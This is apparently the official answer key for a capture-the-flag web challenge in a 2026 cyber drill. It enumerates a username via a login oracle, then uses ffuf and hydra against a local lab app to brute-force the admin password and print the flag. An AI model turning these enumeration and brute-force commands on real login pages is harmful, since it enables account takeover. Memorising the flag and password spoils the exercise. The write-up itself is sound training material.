# Solution — 03-web / hard

**Given to you:** `problem/03-web/hard/` → `problem.md`, `app.py`, `start-site.sh`, `users.txt`, `passwords.txt`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/web-hard
cp problem/03-web/hard/app.py problem/03-web/hard/users.txt problem/03-web/hard/passwords.txt lab/workspace/web-hard/
```

### Step 2 — Start the lab and open TWO shells inside it

**Command (Shell A — runs the target, leave it running)**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/web-hard
python3 app.py
```

**Command (Shell B — the attack shell)**
```bash
./lab/lab.sh shell
cd ~/workspace/web-hard
```

### Step 3 — See the login behaviour (curl)

**Command**
```bash
curl -s -X POST -d 'username=nobody&password=x' http://127.0.0.1:5000/login
curl -s -X POST -d 'username=admin&password=x'  http://127.0.0.1:5000/login
```

**Expected output**
```
Unknown user
Invalid password
```
Different answers for unknown vs real users — that's a username oracle.

### Step 4 — Enumerate the valid username (ffuf)

**Command**
```bash
ffuf -u http://127.0.0.1:5000/login -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'username=FUZZ&password=x' -w users.txt -fr 'Unknown user'
```

**Expected output**
```
admin                   [Status: 401, ...]
```
`-fr 'Unknown user'` filters out the "does not exist" responses, leaving only valid users.

### Step 5 — Brute-force the password (hydra)

**Command**
```bash
hydra -l admin -P passwords.txt -s 5000 -f 127.0.0.1 http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid password"
```

**Expected output**
```
[5000][http-post-form] host: 127.0.0.1   login: admin   password: autumn2026!
```
The string after the last `:` is the **failure** marker; hydra reports the response that lacks it.

### Step 6 — Log in with the recovered credentials (curl)

**Command**
```bash
curl -s -X POST -d 'username=admin&password=autumn2026!' http://127.0.0.1:5000/login \
  | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{brut3_f0rc3d_w3b_l0g1n}
```

### Step 7 — Stop the target

Back in Shell A, press `Ctrl-C`.

### Flag

```
NCD2026{brut3_f0rc3d_w3b_l0g1n}
```
